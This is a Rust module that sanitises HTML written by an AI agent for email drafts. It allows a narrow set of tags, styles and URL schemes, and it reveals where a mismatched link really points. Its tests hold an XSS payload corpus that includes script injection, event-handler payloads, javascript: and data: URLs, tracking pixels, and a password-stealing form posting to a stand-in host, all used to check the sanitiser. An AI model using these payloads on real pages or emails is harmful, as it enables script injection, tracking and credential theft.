//! HTML an agent writes for a draft or a send (#417): only what a formatted email needs, and
//! nothing that runs, loads from the network, or hides where a link goes.

use std::borrow::Cow;
use std::collections::{HashMap, HashSet};

use ammonia::{Builder, UrlRelative};

use crate::MAX_HTML_BYTES;
use crate::rich::escape_html;
use crate::sanitize::{cut_deep_nesting, shallow};

const TAGS: &[&str] = &[
    "h1",
    "h2",
    "h3",
    "h4",
    "h5",
    "h6",
    "p",
    "br",
    "hr",
    "div",
    "span",
    "ul",
    "ol",
    "li",
    "table",
    "thead",
    "tbody",
    "tfoot",
    "tr",
    "th",
    "td",
    "caption",
    "a",
    "b",
    "strong",
    "i",
    "em",
    "u",
    "s",
    "code",
    "pre",
    "blockquote",
    "img",
];

/// Elements dropped with everything in them, rather than leaving their text behind.
const DROPPED: &[&str] = &[
    "script", "style", "title", "iframe", "noscript", "template", "object", "noembed", "noframes", "xmp",
    "textarea", "select",
];

/// The CSS properties a `style` keeps: colour, alignment, emphasis and spacing, none that loads
/// anything or moves content out of place.
const STYLES: &[&str] = &[
    "color",
    "background-color",
    "text-align",
    "vertical-align",
    "font-weight",
    "font-style",
    "text-decoration",
    "padding",
    "margin",
    "border",
    "border-collapse",
    "width",
];

/// `html` with only [`TAGS`], links to the web or a mail address, images from the message's own
/// parts (`cid:`), and `style`s of [`STYLES`]. A link whose text isn't its address is followed by
/// the address, so the reader sees where it goes.
pub fn sanitize_agent_html(html: &str) -> String {
    let html = &html[..html.floor_char_boundary(MAX_HTML_BYTES)];
    let shallow = shallow(html);
    let attributes = |names: &[&'static str]| names.iter().copied().collect::<HashSet<_>>();
    let clean = Builder::empty()
        .tags(attributes(TAGS))
        .clean_content_tags(attributes(DROPPED))
        .generic_attributes(attributes(&["style"]))
        .tag_attributes(HashMap::from([
            ("a", attributes(&["href"])),
            ("img", attributes(&["src", "alt", "width", "height"])),
            ("ol", attributes(&["start"])),
            ("td", attributes(&["colspan", "rowspan"])),
            ("th", attributes(&["colspan", "rowspan"])),
        ]))
        .filter_style_properties(attributes(STYLES))
        .url_schemes(attributes(&["http", "https", "mailto", "cid"]))
        .url_relative(UrlRelative::Deny)
        .link_rel(None)
        .attribute_filter(allowed)
        .clean(shallow.as_deref().unwrap_or(html))
        .to_string();
    show_link_addresses(&cut_deep_nesting(&clean))
}

fn allowed<'v>(element: &str, attribute: &str, value: &'v str) -> Option<Cow<'v, str>> {
    let cid = value
        .trim_start()
        .get(..4)
        .is_some_and(|scheme| scheme.eq_ignore_ascii_case("cid:"));
    let keep = match (element, attribute) {
        ("img", "src") => cid,
        ("a", "href") => !cid,
        (_, "style") => {
            let lower = value.to_ascii_lowercase();
            !lower.contains("url(") && !lower.contains("expression") && !value.contains('\\')
        }
        _ => true,
    };
    keep.then_some(Cow::Borrowed(value))
}

/// `html` as ammonia writes it, with each link whose text isn't its address followed by
/// ` (address)`.
fn show_link_addresses(html: &str) -> String {
    const OPEN: &str = "<a href=\"";
    const CLOSE: &str = "</a>";
    let mut out = String::with_capacity(html.len());
    let mut rest = html;
    while let Some(start) = rest.find(OPEN) {
        let Some(end) = rest[start..].find(CLOSE).map(|end| start + end + CLOSE.len()) else {
            break;
        };
        let link = &rest[start + OPEN.len()..end - CLOSE.len()];
        let (href, inner) = link.split_once("\">").unwrap_or((link, ""));
        let href = unescape(href);
        let text = unescape(&without_tags(inner));
        let text = text.trim();
        out.push_str(&rest[..end]);
        if text != href && Some(text) != href.strip_prefix("mailto:") {
            out.push_str(&format!(" ({})", escape_html(&href)));
        }
        rest = &rest[end..];
    }
    out.push_str(rest);
    out
}

fn without_tags(html: &str) -> String {
    let mut text = String::with_capacity(html.len());
    let mut in_tag = false;
    for c in html.chars() {
        match c {
            '<' => in_tag = true,
            '>' if in_tag => in_tag = false,
            c if !in_tag => text.push(c),
            _ => {}
        }
    }
    text
}

/// Text or an attribute value as html5ever escapes them, back as it reads.
fn unescape(escaped: &str) -> String {
    escaped
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&nbsp;", "\u{a0}")
        .replace("&amp;", "&")
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Every tag of sanitised `html`, whose text has no `<` left unescaped.
    fn tags(html: &str) -> Vec<String> {
        html.split('<')
            .skip(1)
            .map(|rest| rest.split('>').next().unwrap_or_default().to_ascii_lowercase())
            .collect()
    }

    const XSS: &[&str] = &[
        "<script>alert(1)</script>",
        "<SCRIPT SRC=https://tracker.test/x.js></SCRIPT>",
        "<img src=x onerror=alert(1)>",
        "<img src=\"javascript:alert(1)\">",
        "<IMG SRC=JaVaScRiPt:alert('XSS')>",
        "<img src=https://tracker.test/pixel.gif width=1 height=1>",
        "<img src=\"//tracker.test/pixel.gif\">",
        "<img srcset=\"https://tracker.test/a.png 1x\">",
        "<a href=\"javascript:alert(1)\">click</a>",
        "<a href=\"JAVASCRIPT:alert(1)\">click</a>",
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">click</a>",
        "<a href=\"vbscript:msgbox(1)\">click</a>",
        "<a href=\"cid:part@x\">click</a>",
        "<body onload=alert(1)>",
        "<svg onload=alert(1)><circle r=1 /></svg>",
        "<math><mtext><img src=x onerror=alert(1)></mtext></math>",
        "<iframe src=https://tracker.test/frame></iframe>",
        "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
        "<form action=https://tracker.test/steal><input name=password><button>Go</button></form>",
        "<object data=https://tracker.test/x.swf></object>",
        "<embed src=https://tracker.test/x.swf>",
        "<link rel=stylesheet href=https://tracker.test/x.css>",
        "<style>@import 'https://tracker.test/x.css'; body{background:url(https://tracker.test/b)}</style>",
        "<meta http-equiv=refresh content=\"0;url=https://tracker.test/\">",
        "<base href=https://tracker.test/>",
        "<p style=\"background-image:url(https://tracker.test/bg.png)\">x</p>",
        "<p style=\"color:red;background:url(https://tracker.test/bg.png)\">x</p>",
        "<p style=\"width:expression(alert(1))\">x</p>",
        "<p style=\"color:r\\65 d;behavior:url(x.htc)\">x</p>",
        "<p style=\"position:fixed;top:0;left:0\">fake banner</p>",
        "<table background=https://tracker.test/t.png><tr><td background=https://tracker.test/c.png>x</td></tr></table>",
        "<div onclick=alert(1) onmouseover=alert(2)>x</div>",
        "<p class=evil id=x data-x=1 dir=rtl>x</p>",
        "<video src=https://tracker.test/v.mp4 poster=https://tracker.test/p.png></video>",
        "<audio src=https://tracker.test/a.mp3></audio>",
        "<details open ontoggle=alert(1)>x</details>",
        "<marquee onstart=alert(1)>x</marquee>",
        "<noscript><img src=https://tracker.test/ns.gif></noscript>",
        "<template><script>alert(1)</script></template>",
        "\"><script>alert(1)</script>",
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "<!--<script>alert(1)</script>-->",
        "<![CDATA[<script>alert(1)</script>]]>",
    ];

    #[test]
    fn agent_html_drops_the_xss_corpus() {
        let unsafe_tags: Vec<(&str, String)> = XSS
            .iter()
            .flat_map(|payload| {
                tags(&sanitize_agent_html(payload))
                    .into_iter()
                    .filter(|tag| {
                        let name = tag
                            .trim_start_matches('/')
                            .split([' ', '/'])
                            .next()
                            .unwrap_or_default();
                        !TAGS.contains(&name)
                            || tag.contains(" on")
                            || tag.contains("javascript")
                            || tag.contains("data:")
                            || tag.contains("url(")
                            || tag.contains("position")
                            || tag.contains("class=")
                            || tag.contains("id=")
                    })
                    .map(move |tag| (*payload, tag))
            })
            .collect();
        assert_eq!(unsafe_tags, Vec::<(&str, String)>::new());
    }

    #[test]
    fn agent_html_loads_nothing_remote() {
        let loading: Vec<(&str, String)> = XSS
            .iter()
            .map(|payload| (*payload, sanitize_agent_html(payload)))
            .filter(|(_, html)| html.contains("tracker.test"))
            .collect();
        assert_eq!(loading, Vec::<(&str, String)>::new());
    }

    #[test]
    fn agent_html_runs_no_script_text() {
        let alerts: Vec<(&str, String)> = XSS
            .iter()
            .filter(|payload| payload.contains("script>alert"))
            .map(|payload| (*payload, sanitize_agent_html(payload)))
            .filter(|(_, html)| html.contains("<script"))
            .collect();
        assert_eq!(alerts, Vec::<(&str, String)>::new());
    }

    #[test]
    fn agent_html_keeps_the_formatting_subset() {
        let html = "<h2>Plan</h2><p>Hi <b>Ada</b>, <i>see</i> <code>x</code>.</p>\
                    <ul><li>one</li></ul><ol start=\"3\"><li>three</li></ol>\
                    <table><thead><tr><th colspan=\"2\">Q</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>\
                    <blockquote>quoted</blockquote><pre>code</pre>\
                    <p style=\"color:#336;text-align:center\">c</p><img src=\"cid:chart@x\" alt=\"chart\">";
        assert_eq!(sanitize_agent_html(html), html);
    }

    #[test]
    fn agent_html_shows_the_address_of_a_link_that_reads_otherwise() {
        assert_eq!(
            sanitize_agent_html("<a href=\"https://evil.test/login?a=1&amp;b=2\">https://bank.test</a>"),
            "<a href=\"https://evil.test/login?a=1&amp;b=2\">https://bank.test</a> (https://evil.test/login?a=1&amp;b=2)"
        );
    }

    #[test]
    fn agent_html_leaves_a_link_that_reads_as_its_address() {
        let html = "<a href=\"https://example.org/\">https://example.org/</a> <a href=\"mailto:ada@example.org\">ada@example.org</a>";
        assert_eq!(sanitize_agent_html(html), html);
    }

    #[test]
    fn agent_html_escapes_the_address_it_shows() {
        assert_eq!(
            sanitize_agent_html("<a href='https://x.test/\"&lt;b&gt;'>here</a>"),
            "<a href=\"https://x.test/&quot;&lt;b&gt;\">here</a> (https://x.test/&quot;&lt;b&gt;)"
        );
    }
}
